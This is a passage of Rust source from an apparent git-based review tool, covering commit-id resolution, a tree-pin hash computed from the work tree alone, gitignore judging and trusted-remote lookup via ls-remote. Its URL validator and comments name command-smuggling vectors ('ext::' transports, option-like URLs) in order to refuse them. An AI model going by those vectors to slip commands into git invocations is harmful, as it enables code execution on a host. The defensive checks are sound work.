///
/// # Errors
/// Returns an error if `git` cannot be executed or the reset fails.
pub fn reset_hard(dir: &Path, reference: &str) -> Result<()> {
    valid_ref(reference)?;
    git_must(dir, &["reset", "--hard", reference])?;
    Ok(())
}

/// The commit `reference` names, or `None` if this repo does not have one.
///
/// **Not [`rev`].** Plain `rev-parse` is a *parser*: handed a 40-character hex string it exits 0
/// and echoes it back whether or not the object exists, because that is already a well-formed
/// object name. So `rev` answers "is this spellable", and using it to mean "is this a commit I
/// have" once made a fabricated sha read as a real commit. `--verify --quiet` with `^{commit}` is
/// the question that actually looks the object up, and it is the one every caller wanting
/// existence must ask.
///
/// # Errors
/// Returns an error if `git` cannot be executed.
pub fn rev_commit(dir: &Path, reference: &str) -> Result<Option<String>> {
    valid_ref(reference)?;
    Ok(git(
        dir,
        &[
            "rev-parse",
            "--verify",
            "--quiet",
            &format!("{reference}^{{commit}}"),
        ],
    )?
    .filter(|s| !s.is_empty()))
}

/// The full object id of the commit whose id is, or begins with, `sha` — what a review records, so
/// that the land gate, which compares the recorded id with the head it lands as strings, can match
/// it. A recorded `a601219d` never equalled the head `a601219defc7…` it abbreviated, and the merge
/// queue refused the landing as reviewed against another commit.
///
/// Refused: anything but 4 to 64 hex digits; an id no commit here has; a prefix more than one commit
/// shares; a hex string git resolves as a ref name rather than as an id (its answer would not
/// begin with `sha`); and an annotated tag object's id, which peels to the commit it tags (whose id
/// does not begin with `sha` either), each named as what it is.
///
/// # Errors
/// One of the refusals above, or `git` cannot be run.
pub fn full_commit_id(dir: &Path, sha: &str) -> Result<String> {
    let given = sha.to_ascii_lowercase();
    anyhow::ensure!(
        (4..=64).contains(&given.len()) && given.chars().all(|c| c.is_ascii_hexdigit()),
        "`{sha}` is not a commit id: give 4 to 64 hex digits"
    );
    if let Some(full) = rev_commit(dir, &given)? {
        if full.starts_with(&given) {
            return Ok(full);
        }
        // Peeled to a commit whose id does not begin with it: either a ref name, or the id of an
        // annotated tag object, which `^{commit}` peels to the commit it tags. Only a tag object's
        // own id begins with the prefix when peeled no further than `^{tag}`.
        let tag = git(
            dir,
            &[
                "rev-parse",
                "--verify",
                "--quiet",
                &format!("{given}^{{tag}}"),
            ],
        )?
        .filter(|t| t.starts_with(&given));
        match tag {
            Some(tag) => anyhow::bail!(
                "`{sha}` is the id of an annotated tag ({tag}), which tags the commit {full}: give \
                 the commit's id"
            ),
            None => anyhow::bail!(
                "`{sha}` names a ref here (it resolves to {full}), not a commit id: give the \
                 commit's id"
            ),
        }
    }
    let candidates = git(dir, &["rev-parse", &format!("--disambiguate={given}")])?
        .map_or(0, |out| {
            out.lines().filter(|l| !l.trim().is_empty()).count()
        });
    if candidates > 1 {
        anyhow::bail!(
            "`{sha}` is ambiguous in {}: {candidates} objects begin with it — give more of the \
             commit's id",
            dir.display()
        );
    }
    anyhow::bail!("`{sha}` names no commit in {}", dir.display())
}

/// Whether `reference` resolves to a commit in `dir`.
fn exists(dir: &Path, reference: &str) -> Result<bool> {
    Ok(rev_commit(dir, reference)?.is_some())
}

/// The framing version a tree pin's hash starts with ([`tree_pin`]).
const PIN_FRAMING: &[u8] = b"jkb-tree-pin/v4\n";

/// One pinned path's kind.
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord)]
pub(crate) enum PinKind {
    /// A regular file with no owner execute bit.
    File,
    /// A regular file with the owner execute bit (git's rule for the executable mode).
    Exec,
    /// A symbolic link; pinned by its target's text, never followed.
    Link,
}

impl PinKind {
    pub(crate) const fn as_str(self) -> &'static str {
        match self {
            Self::File => "file",
            Self::Exec => "exec",
            Self::Link => "link",
        }
    }
}

/// What a pin's walk saw: the pin, and the `.gitignore` files that decided what it left out.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct PinnedTree {
    /// The pin.
    pub pin: jkb_core::exec::TreePin,
    /// Every `.gitignore` file the walk applied, by path from the top, with its bytes. The host
    /// holds this to its clean clone's own set ([`ignore_rules_drift`]): the rules that leave files
    /// out of the pin must be the ones already on main.
    pub gitignores: BTreeMap<Vec<u8>, Vec<u8>>,
    /// The repository's top level, which every pinned path is relative to.
    pub top: PathBuf,
    /// Every pinned path, in byte order, with its kind and its digest — what the pin hashed, and
    /// what [`tree_diff`] diffs.
    pub(crate) entries: Vec<(Vec<u8>, PinKind, Vec<u8>)>,
    /// Every path the walk judged ignored and did not enter or pin.
    pub(crate) ignored: std::collections::HashSet<Vec<u8>>,
}

/// How a pinned tree's `.gitignore` set differs from main's ([`ignore_rules_drift`]).
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum IgnoreDrift {
    /// A `.gitignore` main does not have.
    Added(Vec<u8>),
    /// A `.gitignore` main has and the pinned tree does not.
    Removed(Vec<u8>),
    /// A `.gitignore` both have, with other bytes.
    Changed(Vec<u8>),
}

impl std::fmt::Display for IgnoreDrift {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        let (what, p) = match self {
            Self::Added(p) => ("adds", p),
            Self::Removed(p) => ("removes", p),
            Self::Changed(p) => ("changes", p),
        };
        write!(f, "{what} {}", String::from_utf8_lossy(p))
    }
}

/// How `pinned`'s `.gitignore` set differs from `main`'s — empty when they are equal, paths and
/// bytes. **A pure function**: the runner calls it with the set its own walk of the request found
/// ([`PinnedTree::gitignores`]) and the set its walk of the host's clean clone of `origin/main`
/// found, and refuses the request at review on any difference ("this request changes the ignore
/// rules; land that change first"), because ignored files are exactly what the pin does not cover.
#[must_use]
pub fn ignore_rules_drift(
    pinned: &BTreeMap<Vec<u8>, Vec<u8>>,
    main: &BTreeMap<Vec<u8>, Vec<u8>>,
) -> Vec<IgnoreDrift> {
    let mut drift = Vec::new();
    for (path, bytes) in pinned {
        match main.get(path) {
            None => drift.push(IgnoreDrift::Added(path.clone())),
            Some(b) if b != bytes => drift.push(IgnoreDrift::Changed(path.clone())),
            Some(_) => {}
        }
    }
    for path in main.keys() {
        if !pinned.contains_key(path) {
            drift.push(IgnoreDrift::Removed(path.clone()));
        }
    }
    drift
}

/// A throwaway repository holding only a pinned tree's `.gitignore` files, at their paths, where
/// `check-ignore` decides what they ignore — so the rules are gitignore's own, from the same git
/// binary on both sides, and nothing of the request repository's `.git` (its index, its
/// `info/exclude`, its config) takes part. Deleted with the guard.
///
/// Beside those files it applies one more rule set, **built into the binary**: the roots jkb itself
/// makes session worktrees under ([`crate::session::excluded_root_patterns`]: `/.jkb/` and the
/// agent worktree root), which jkb writes to `info/exclude` and so no `.gitignore` of another
/// project names. They are written to a file in the judge's own git directory and given as its
/// `core.excludesFile`, so git ranks them below every `.gitignore`: a committed `!/.jkb/` turns
/// the rule off, which pins more, never less.
struct IgnoreJudge {
    dir: PathBuf,
    /// The built-in rules file, inside the judge's own `.git`.
    builtin: PathBuf,
}

impl IgnoreJudge {
    fn new() -> Result<Self> {
        let token = jkb_core::roles::fresh_token().map_err(|e| anyhow::anyhow!("{e}"))?;
        let name: String = token
            .chars()
            .filter(char::is_ascii_alphanumeric)
            .take(24)
            .collect();
        let dir = std::env::temp_dir().join(format!("jkb-pin-ignore-{name}"));
        fs::create_dir(&dir).with_context(|| format!("creating {}", dir.display()))?;
        let builtin = dir.join(".git").join("jkb-builtin-excludes");
        let judge = Self { dir, builtin };
        // Not through `checked`: the directory is not a repository until this runs, and it is ours.
        let out = git_cmd(&judge.dir, &["init", "-q"])
            .output()
            .context("running `git init` for the pin's ignore rules")?;
        anyhow::ensure!(
            out.status.success(),
            "`git init` failed: {}",
            String::from_utf8_lossy(&out.stderr).trim()
        );
        let mut rules = crate::session::excluded_root_patterns().join("\n");
        rules.push('\n');
        fs::write(&judge.builtin, rules)
            .with_context(|| format!("writing {}", judge.builtin.display()))?;
        Ok(judge)
    }

    /// Place a `.gitignore` found at `rel` (from the top) with `bytes`.
    fn add(&self, rel: &[u8], bytes: &[u8]) -> Result<()> {
        use std::os::unix::ffi::OsStrExt as _;
        let path = self.dir.join(std::ffi::OsStr::from_bytes(rel));
        if let Some(parent) = path.parent() {
            fs::create_dir_all(parent).with_context(|| format!("creating {}", parent.display()))?;
        }
        fs::write(&path, bytes).with_context(|| format!("writing {}", path.display()))
    }

    /// Which of `paths` (from the top; a directory's ends with `/`) are ignored.
    fn ignored(&self, paths: &[Vec<u8>]) -> Result<std::collections::HashSet<Vec<u8>>> {
        use std::io::Write as _;
        use std::process::Stdio;
        if paths.is_empty() {
            return Ok(std::collections::HashSet::new());
        }
        let excludes = format!("core.excludesFile={}", self.builtin.display());
        let args = [
            "-c",
            excludes.as_str(),
            "-c",
            "core.ignoreCase=false",
            "check-ignore",
            "--no-index",
            "--stdin",
            "-z",
            "-v",
            "-n",
        ];
        checked(&self.dir, &args)?;
        let mut child = git_cmd(&self.dir, &args)
            .stdin(Stdio::piped())
            .stdout(Stdio::piped())
            .stderr(Stdio::piped())
            .spawn()
            .context("running `git check-ignore` for the pin")?;
        let mut stdin = child.stdin.take().context("check-ignore's stdin")?;
        // `check-ignore --stdin` reads each path as a PATHSPEC, so a top-level name like `:(top)target`
        // or `:/target` was judged as `target` — ignored, its contents left out of the pin — and
        // unsupported magic (`:(icase)…`) failed the pin outright (measured, git 2.51.1).
        // `--literal-pathspecs` is refused by check-ignore. Every path is asked as `./<path>`, which
        // no magic begins with, and the prefix is taken off the answer; here, so no caller has to
        // remember it.
        let input: Vec<u8> = paths
            .iter()
            .flat_map(|p| {
                b"./"
                    .iter()
                    .chain(p.iter())
                    .copied()
                    .chain(std::iter::once(0))
            })
            .collect();
        let writer = std::thread::spawn(move || stdin.write_all(&input));
        let out = child
            .wait_with_output()
            .context("waiting for `git check-ignore`")?;
        writer
            .join()
            .map_err(|_| anyhow::anyhow!("check-ignore's writer panicked"))?
            .context("writing to `git check-ignore`")?;
        // Exit 1 means "nothing matched", which `-n` still reports path by path.
        anyhow::ensure!(
            matches!(out.status.code(), Some(0 | 1)),
            "`git check-ignore` failed: {}",
            String::from_utf8_lossy(&out.stderr).trim()
        );
        // Records of four fields: source, line, pattern, path. A path is ignored when a pattern
        // matched and it is not a negation.
        let fields: Vec<&[u8]> = out.stdout.split(|b| *b == 0).collect();
        let mut ignored = std::collections::HashSet::new();
        for rec in fields.chunks(4).filter(|r| r.len() == 4) {
            let pattern = rec[2];
            if !pattern.is_empty() && !pattern.starts_with(b"!") {
                let path = rec[3].strip_prefix(b"./").unwrap_or(rec[3]);
                ignored.insert(path.to_vec());
            }
        }
        Ok(ignored)
    }
}

impl Drop for IgnoreJudge {
    fn drop(&mut self) {
        let _ = fs::remove_dir_all(&self.dir);
    }
}

/// The blake3 of a regular file's bytes, read without following a link (a link swapped in since it
/// was looked at is refused, not read through).
fn file_digest(path: &Path) -> Result<Vec<u8>> {
    use rustix::fs::{Mode, OFlags};
    let fd = rustix::fs::open(
        path,
        OFlags::RDONLY | OFlags::NOFOLLOW | OFlags::NONBLOCK | OFlags::CLOEXEC,
        Mode::empty(),
    )
    .with_context(|| format!("opening {} without following a link", path.display()))?;
    let mut file = fs::File::from(fd);
    anyhow::ensure!(
        file.metadata()?.is_file(),
        "{} is no longer a regular file",
        path.display()
    );
    let mut hasher = blake3::Hasher::new();
    std::io::copy(&mut file, &mut hasher).with_context(|| format!("reading {}", path.display()))?;
    Ok(hasher.finalize().as_bytes().to_vec())
}

/// [`pin_tree`]'s refusal of a tree it will not pin — a request directory the ignore rules
/// cover, a nested repository, a FIFO or socket, a repository with no commit — as opposed to a fault
/// on the way (an unreadable file, git not running, no temporary directory). A runner refuses a
/// request only for this; a fault leaves it pending (`jkb exec pin --json`).
#[derive(Debug)]
pub struct NotPinnable(pub String);

impl std::fmt::Display for NotPinnable {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.write_str(&self.0)
    }
}

impl std::error::Error for NotPinnable {}

/// A [`NotPinnable`] of one cause worth naming: an entry the caller's sandbox masks. Bubblewrap
/// masks a file it denies by binding `/dev/null` over it, so from inside the sandbox the pin's walk
/// finds a character device where the host sees a file, and the request could never be pinned from
/// here. Its source is the [`NotPinnable`], so every reader that asks for that one still finds it
/// (`jkb exec diff` and `jkb code` report it as `unpinnable`); `jkb exec pin --json` names this one
/// `sandbox_masked`, with the remedy.
#[derive(Debug)]
pub struct SandboxMasked {
    /// The masked entry.
    pub path: PathBuf,
    inner: NotPinnable,
}

impl SandboxMasked {
    pub(crate) fn at(path: &Path) -> Self {
        Self {
            path: path.to_owned(),
            inner: NotPinnable(format!(
                "not pinnable: {} is masked by the sandbox",
                path.display()
            )),
        }
    }
}

impl std::fmt::Display for SandboxMasked {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        write!(
            f,
            "{} is masked by your sandbox (a /dev/null placeholder), so this directory cannot be \
             pinned from here. File the request with --dir at the repository root and point the \
             program at your worktree (e.g. --manifest-path <worktree>/Cargo.toml, git -C \
             <worktree>)",
            self.path.display()
        )
    }
}

impl std::error::Error for SandboxMasked {
    fn source(&self) -> Option<&(dyn std::error::Error + 'static)> {
        Some(&self.inner)
    }
}

/// Whether `meta` is how a sandbox masks a denied file: a character device with `/dev/null`'s
/// device number (1:3 on Linux, where bubblewrap does it). Compared against `/dev/null` itself, so
/// no platform's device encoding is written down here; any other device is not a mask.
fn is_sandbox_mask(meta: &fs::Metadata) -> bool {
    use std::os::unix::fs::{FileTypeExt as _, MetadataExt as _};
    meta.file_type().is_char_device()
        && fs::metadata("/dev/null")
            .is_ok_and(|null| null.file_type().is_char_device() && null.rdev() == meta.rdev())
}

/// The tree pin of the repository containing `dir` (the Executions design), or `None` when `dir` is
/// in no repository ([`pin_tree`]'s pin).
///
/// # Errors
/// As [`pin_tree`].
pub fn tree_pin(dir: &Path) -> Result<Option<jkb_core::exec::TreePin>> {
    Ok(pin_tree(dir)?.map(|t| t.pin))
}

/// The tree pin of the repository containing `dir`, and the `.gitignore` set it applied — or `None`
/// when `dir` is in no repository.
///
/// **The pin trusts nothing in `.git`** (framing v4). Five holes in three review rounds — the
/// index's flags, nested repositories, `info/exclude`, attributes, then replace refs and unverified
/// loose objects — had one shape: the pin learned a fact about the tree by reading git state the
/// dev container can write, and a forged `HEAD`, `packed-refs` or `objects/info/alternates` would
/// have been the next. So the pin is computed from the work tree alone:
///
/// - **every path** below the top that the ignore rules do not ignore, skipping
///   only the top-level `.git`, walked without following a link, is pinned as `(path, kind,
///   digest)`: `file` or `exec` (the owner execute bit, as git decides the mode) with the blake3 of
///   its bytes, or `link` with its target's text. A link is never followed: a target outside the
///   tree is pinned as text, a stated residual.
/// - **the ignore rules** are the tree's own `.gitignore` files plus jkb's built-in session roots,
///   `/.jkb/` and the agent worktree root ([`crate::session::excluded_root_patterns`]: the list jkb
///   writes to `info/exclude`, fixed in the binary), ranked below every `.gitignore`. What they
///   ignore is decided by `git check-ignore` in a throwaway repository holding only those files at
///   their paths ([`IgnoreJudge`]), so gitignore's own rules apply and nothing of the request
///   repository takes part: not `info/exclude`, not `core.excludesFile`. A directory it ignores is never walked
///   (`target/`, `node_modules`), and a `.gitignore` inside one is never read, as git does. The set
///   applied is returned ([`PinnedTree::gitignores`]) for the host to hold to main's
///   ([`ignore_rules_drift`]).
/// - **`head`** is `rev-parse HEAD`, a label for the operator only: nothing in the digest depends
///   on it, or on anything else `.git` says.
///
/// **The framing, version 4** — main and the CLI run this same function, and a change to it is a
/// new version (v4 added the built-in session roots): blake3 over `jkb-tree-pin/v4\n`, then for each pinned path in byte order three
/// frames — the path's bytes, its kind, its digest — where a frame is the length as a
/// little-endian `u64` followed by the bytes.
///
/// **Not pinnable — refused rather than pinned in part:** a request directory the ignore rules
/// cover (nothing in it would be pinned); a `.git` below the top that the rules do not ignore
/// (a nested repository, or a populated submodule — neither's own state is read); and anything that
/// is not a file, a directory or a link (a FIFO, a socket).
///
/// **What it does not cover**, stated by the design: ignored files (exactly main's rules, once the
/// host has held the set to main's, and the files under jkb's session roots, as `target/`'s);
/// `.git` itself; and a change made between the pin check and the
/// moment a run reads the file.
///
/// # Errors
/// "not pinnable" for the cases above; the audit's refusal (a repository whose own config names a
/// program); a repository with no commit; an unreadable path; or `git` failing to run.
pub fn pin_tree(dir: &Path) -> Result<Option<PinnedTree>> {
    use std::os::unix::ffi::OsStrExt as _;
    let Some(top) = root(dir)? else {
        return Ok(None);
    };
    let head = git(&top, &["rev-parse", "--verify", "--quiet", "HEAD^{commit}"])?
        .filter(|h| !h.is_empty())
        .ok_or_else(|| {
            NotPinnable(format!(
                "{} has no commit to label the pin with",
                top.display()
            ))
        })?;
    let judge = IgnoreJudge::new()?;
    let mut walk = PinWalk {
        top: &top,
        judge: &judge,
        gitignores: BTreeMap::new(),
        pinned: Vec::new(),
        walked_dirs: std::collections::HashSet::new(),
        ignored: std::collections::HashSet::new(),
    };
    walk.run()?;

    if let Ok(rel) = dir.strip_prefix(&top) {
        let rel = rel.as_os_str().as_bytes();
        // The request directory must be one the walk entered: every directory on its way down
        // that the rules ignore was skipped.
        let mut at = 0;
        let mut prefix = Vec::new();
        while !rel.is_empty() {
            let end = rel[at..]
                .iter()
                .position(|b| *b == b'/')
                .map_or(rel.len(), |p| at + p);
            prefix.clear();
            prefix.extend_from_slice(&rel[..end]);
            if !walk.walked_dirs.contains(&prefix) {
                return Err(NotPinnable(format!(
                    "not pinnable: {} is ignored by the repository's .gitignore or by jkb's own \
                     session roots, so nothing in it would be pinned — run from a directory the \
                     repository tracks",
                    dir.display()
                ))
                .into());
            }
            if end == rel.len() {
                break;
            }
            at = end + 1;
        }
    }

    walk.pinned.sort();
    let mut hasher = blake3::Hasher::new();
    hasher.update(PIN_FRAMING);
    for (path, kind, digest) in &walk.pinned {
        for part in [path.as_slice(), kind.as_str().as_bytes(), digest.as_slice()] {
            hasher.update(&u64::try_from(part.len()).unwrap_or(u64::MAX).to_le_bytes());
            hasher.update(part);
        }
    }
    Ok(Some(PinnedTree {
        pin: jkb_core::exec::TreePin {
            head,
            changes: hasher.finalize().to_hex().to_string(),
        },
        gitignores: walk.gitignores,
        entries: walk.pinned,
        ignored: walk.ignored,
        top,
    }))
}

/// [`pin_tree`]'s walk, a directory level at a time: each level's `.gitignore` files are placed in
/// the judge before that level's entries are asked about, so a directory's rules apply to what is
/// in it, and one `check-ignore` call serves a whole level.
struct PinWalk<'a> {
    top: &'a Path,
    judge: &'a IgnoreJudge,
    gitignores: BTreeMap<Vec<u8>, Vec<u8>>,
    pinned: Vec<(Vec<u8>, PinKind, Vec<u8>)>,
    walked_dirs: std::collections::HashSet<Vec<u8>>,
    /// Every entry the rules ignored, as the walk judged it (a directory's contents are not walked,
    /// so they are covered by it).
    ignored: std::collections::HashSet<Vec<u8>>,
}

impl PinWalk<'_> {
    fn abs(&self, rel: &[u8]) -> PathBuf {
        use std::os::unix::ffi::OsStrExt as _;
        self.top.join(std::ffi::OsStr::from_bytes(rel))
    }

    fn join(dir: &[u8], name: &[u8]) -> Vec<u8> {
        let mut p = dir.to_vec();
        if !p.is_empty() {
            p.push(b'/');
        }
        p.extend_from_slice(name);
        p
    }

    fn run(&mut self) -> Result<()> {
        use std::os::unix::ffi::OsStrExt as _;
        use std::os::unix::fs::PermissionsExt as _;
        let mut level: Vec<Vec<u8>> = vec![Vec::new()];
        while !level.is_empty() {
            // This level's entries, and its directories' `.gitignore` files into the judge.
            let mut entries: Vec<(Vec<u8>, fs::FileType)> = Vec::new();
            for dir in &level {
                let here = self.abs(dir);
                let mut names: Vec<(Vec<u8>, fs::FileType)> = fs::read_dir(&here)
                    .with_context(|| format!("reading {}", here.display()))?
                    .map(|e| {
                        let e = e?;
                        Ok((e.file_name().as_bytes().to_vec(), e.file_type()?))
                    })
                    .collect::<std::io::Result<_>>()
                    .with_context(|| format!("reading {}", here.display()))?;
                names.sort_by(|a, b| a.0.cmp(&b.0));
                for (name, ty) in names {
                    if name == b".git" {
                        if dir.is_empty() {
                            continue;
                        }
                        return Err(NotPinnable(format!(
                            "not pinnable: {} is a nested repository or a populated submodule, \
                             whose own state the pin does not read. Move it out of the \
                             repository (`git worktree remove` for a worktree), or ignore it in a \
                             committed .gitignore: the pin does not read .git/info/exclude or \
                             core.excludesFile, which the container can write",
                            here.display()
                        ))
                        .into());
                    }
                    let path = Self::join(dir, &name);
                    if name == b".gitignore" && ty.is_file() {
                        let bytes = fs::read(self.abs(&path))
                            .with_context(|| format!("reading {}", self.abs(&path).display()))?;
                        self.judge.add(&path, &bytes)?;
                        self.gitignores.insert(path.clone(), bytes);
                    }
                    entries.push((path, ty));
                }
            }
            let asked: Vec<Vec<u8>> = entries
                .iter()
                .map(|(p, ty)| {
                    let mut q = p.clone();
                    if ty.is_dir() {
                        q.push(b'/');
                    }
                    q
                })
                .collect();
            let ignored = self.judge.ignored(&asked)?;
            let mut next = Vec::new();
            for ((path, ty), q) in entries.into_iter().zip(asked) {
                // An ignored `.gitignore` still applies, as git reads it; it is simply not pinned.
                if ignored.contains(&q) || ignored.contains(&path) {
                    self.ignored.insert(path);
                    continue;
                }
                if ty.is_dir() {
                    self.walked_dirs.insert(path.clone());
                    next.push(path);
                } else if ty.is_symlink() {
                    let target = fs::read_link(self.abs(&path))
                        .with_context(|| format!("reading {}", self.abs(&path).display()))?;
                    self.pinned
                        .push((path, PinKind::Link, target.as_os_str().as_bytes().to_vec()));
                } else if ty.is_file() {
                    let abs = self.abs(&path);
                    let mode = fs::symlink_metadata(&abs)
                        .with_context(|| format!("reading {}", abs.display()))?
                        .permissions()
                        .mode();
                    let kind = if mode & 0o100 == 0 {
                        PinKind::File
                    } else {
                        PinKind::Exec
                    };
                    self.pinned.push((path, kind, file_digest(&abs)?));
                } else {
                    let abs = self.abs(&path);
                    if fs::symlink_metadata(&abs).is_ok_and(|m| is_sandbox_mask(&m)) {
                        return Err(SandboxMasked::at(&abs).into());
                    }
                    return Err(NotPinnable(format!(
                        "not pinnable: {} is neither a file, a directory nor a link",
                        abs.display()
                    ))
                    .into());
                }
            }
            level = next;
        }
        Ok(())
    }
}

// ---- the trusted base and the diff a run request is reviewed against ----------------------------

/// The empty tree, in each object format: what `GIT_ATTR_SOURCE` points the diff's attributes at, so
/// no `.gitattributes` from either tree (`-diff`, a `diff=` driver) changes what the operator sees.
const EMPTY_TREE_SHA1: &str = "4b825dc642cb6eb9a060e54bf8d69288fbee4904";
const EMPTY_TREE_SHA256: &str = "6ef19b41225c5369f1c104d45d8d85efa9b057b53b14b4b9b939dd74decc5321";

/// Where a trusted base came from.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum BaseSource {
    /// The remote itself, asked by `git ls-remote` on the host.
    LsRemote,
    /// The host's clean clone of the same remote (Code Factory's, for jkb).
    Clone,
}

impl BaseSource {
    /// The wire spelling.
    #[must_use]
    pub const fn as_str(self) -> &'static str {
        match self {
            Self::LsRemote => "ls-remote",
            Self::Clone => "clone",
        }
    }
}

/// A ref of a trusted remote the host verified, from the remote or from a clone the container cannot
/// write: its default branch (a base, [`trusted_base`]), or a branch named ([`trusted_branch`]).
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct TrustedBase {
    /// The commit.
    pub sha: String,
    /// The ref it is the tip of (`refs/heads/main`).
    pub ref_name: String,
    pub source: BaseSource,
    /// The remote URL it was asked of.
    pub url: String,
    /// For a base from the clean clone: when it last fetched (its `FETCH_HEAD`'s modification
    /// time, ms since the epoch), or `None` when it never has or that cannot be read.
    pub fetched_at_ms: Option<u64>,
    /// For a base from the clean clone that was read because the remote itself was asked and did
    /// not answer ([`trusted_base`], never [`trusted_base_offline`]): why.
    pub remote_error: Option<String>,
}

/// Why no base could be verified — said to the operator above the diff, never a failure of the
/// preview.
#[derive(Debug)]
pub struct BaseUnverified(pub String);

impl std::fmt::Display for BaseUnverified {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.write_str(&self.0)
    }
}

impl std::error::Error for BaseUnverified {}

/// The trusted remote answered, and has no branch of the name [`trusted_branch`] asked for.
#[derive(Debug)]
pub struct BranchAbsent(pub String);

impl std::fmt::Display for BranchAbsent {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.write_str(&self.0)
    }
}

impl std::error::Error for BranchAbsent {}

fn is_oid(s: &str) -> bool {
    matches!(s.len(), 40 | 64)
        && s.bytes()
            .all(|b| b.is_ascii_hexdigit() && !b.is_ascii_uppercase())
}

/// Whether `url` is one `ls-remote` may be asked of on the host: `https://`, `ssh://`, or scp-like
/// `[user@]host:path` — never a `<transport>::<address>` (git runs `git-remote-<transport>`, and
/// `ext::` runs any command), never a local path (its `upload-pack` reads a repository's config
/// nothing audited), never one that starts with `-` (an option). `GIT_ALLOW_PROTOCOL` enforces the
/// same on git's side; this says why in words, before anything is spawned.
fn remote_url_problem(url: &str) -> Option<String> {
    if url.is_empty() {
        return Some("the remote has no URL".to_owned());
    }
    if url.starts_with('-') || url.contains("::") || url.chars().any(char::is_control) {
        return Some(format!("{url:?} is not a URL jkb asks the network about"));
    }
    if url.starts_with("https://") || url.starts_with("ssh://") {
        return None;
    }
    if url.contains("://") {
        return Some(format!(
            "{url:?}: only https and ssh remotes are asked (plain http and git:// can be answered \
             by anyone on the path)"
        ));
    }
    // scp-like: a host part with no `/` before the first `:`.
    match url.split_once(':') {
        Some((host, path)) if !host.is_empty() && !host.contains('/') && !path.is_empty() => {
            if host.rsplit('@').next().is_some_and(|h| h.starts_with('-')) {
                Some(format!("{url:?}: the host is an option"))
            } else {
                None
            }
        }
        _ => Some(format!(
            "{url:?} is a local path, not a remote the host can verify against"
        )),
    }
}

/// `remote.origin.url` of the repository containing `dir`, from its audited config.
fn origin_url(dir: &Path) -> Result<Option<String>> {
    Ok(git(dir, &["config", "--get", "remote.origin.url"])?.filter(|u| !u.is_empty()))
}

/// The same remote, spelt either way: trailing `/` and `.git` aside.
fn same_remote(a: &str, b: &str) -> bool {
    let norm = |u: &str| {
        let u = u.trim_end_matches('/');
        u.strip_suffix(".git").unwrap_or(u).to_owned()
    };
    norm(a) == norm(b)
}

/// `git ls-remote --symref -- <url> HEAD` in `dir`, hooks off and audited, network protocols held
/// to https and ssh, no prompt: the remote's default branch and its tip.
fn ls_remote_head(dir: &Path, url: &str) -> Result<(String, String)> {
    if let Some(why) = remote_url_problem(url) {
        return Err(BaseUnverified(why).into());
    }
    let out = ls_remote(dir, url, "HEAD")?;
    if !out.status.success() {
        return Err(BaseUnverified(format!(
            "git ls-remote {url} failed: {}",
            String::from_utf8_lossy(&out.stderr).trim()
        ))
        .into());
    }
    let text = String::from_utf8_lossy(&out.stdout);
    let mut branch = None;
    let mut tip = None;
    for line in text.lines() {
        if let Some(rest) = line.strip_prefix("ref: ") {
            if let Some((r, "HEAD")) = rest.split_once('\t') {
                branch = Some(r.to_owned());
            }
        } else if let Some((sha, "HEAD")) = line.split_once('\t') {
            tip = Some(sha.to_owned());
        }
    }
    match (tip, branch) {
        (Some(sha), Some(r)) if is_oid(&sha) && r.starts_with("refs/heads/") => Ok((sha, r)),
        _ => Err(BaseUnverified(format!(
            "git ls-remote {url} named no default branch and tip: {}",
            text.trim()
        ))
        .into()),
    }
}

/// `git ls-remote -- <url> refs/heads/<branch>`, as [`ls_remote_head`] asks: the tip of `branch` on
/// the remote. [`BranchAbsent`] when the remote answered and has no such branch.
fn ls_remote_branch(dir: &Path, url: &str, branch: &str) -> Result<String> {
    if let Some(why) = remote_url_problem(url) {
        return Err(BaseUnverified(why).into());
    }
    let wanted = format!("refs/heads/{branch}");
    let out = ls_remote(dir, url, &wanted)?;
    if !out.status.success() {
        return Err(BaseUnverified(format!(
            "git ls-remote {url} failed: {}",
            String::from_utf8_lossy(&out.stderr).trim()
        ))
        .into());
    }
    branch_tip_in(&String::from_utf8_lossy(&out.stdout), branch, url)
}

/// The tip of `refs/heads/<branch>` in `ls-remote`'s output. A pattern matches any ref that ends in
/// it (`refs/remotes/x/refs/heads/<branch>` too), so only the line naming exactly that ref counts.
fn branch_tip_in(listing: &str, branch: &str, url: &str) -> Result<String> {
    let wanted = format!("refs/heads/{branch}");
    let mut tips = listing
        .lines()
        .filter_map(|line| match line.split_once('\t') {
            Some((sha, r)) if r == wanted => Some(sha),
            _ => None,
        });
    match (tips.next(), tips.next()) {
        (Some(sha), None) if is_oid(sha) => Ok(sha.to_owned()),
        (None, _) => Err(BranchAbsent(format!("{url} has no branch {branch}")).into()),
        _ => Err(BaseUnverified(format!(
            "git ls-remote {url} named no single tip for {wanted}: {}",
            listing.trim()
        ))
        .into()),
    }
}

/// The `ls-remote` spawn itself, with no word about the URL: git's own protocol policy is what
/// this holds to https and ssh (`GIT_ALLOW_PROTOCOL` outranks any `protocol.*` config), and the
/// audit what keeps a repository's config from naming a program. Measured apart from
/// [`remote_url_problem`] by `ls_remote_runs_nothing_a_repository_names`.
fn ls_remote(dir: &Path, url: &str, pattern: &str) -> Result<std::process::Output> {
    let args = [
        "-c",
        "protocol.allow=never",
        "-c",
        "protocol.https.allow=always",
        "-c",
        "protocol.ssh.allow=always",
        "ls-remote",
        "--symref",
        "--",
        url,
        pattern,
    ];
    checked(dir, &args)?;
    git_cmd(dir, &args)
        .env("GIT_ALLOW_PROTOCOL", "https:ssh")
        .env("GIT_TERMINAL_PROMPT", "0")
        .env("GCM_INTERACTIVE", "never")
        .stdin(std::process::Stdio::null())
        .output()
        .context("running `git ls-remote`")
}

/// `git init -q --template=` of the personal-identifier scan's throwaway view (`scrub::View`), a
/// directory the caller just made: no template, so no hooks, and hooks-off besides. Not through
/// [`checked`]: the directory is not a repository until this runs, and it is ours.
///
/// # Errors
/// `git` cannot be run, or refuses.
pub(crate) fn scrub_view_init(dir: &Path) -> Result<()> {
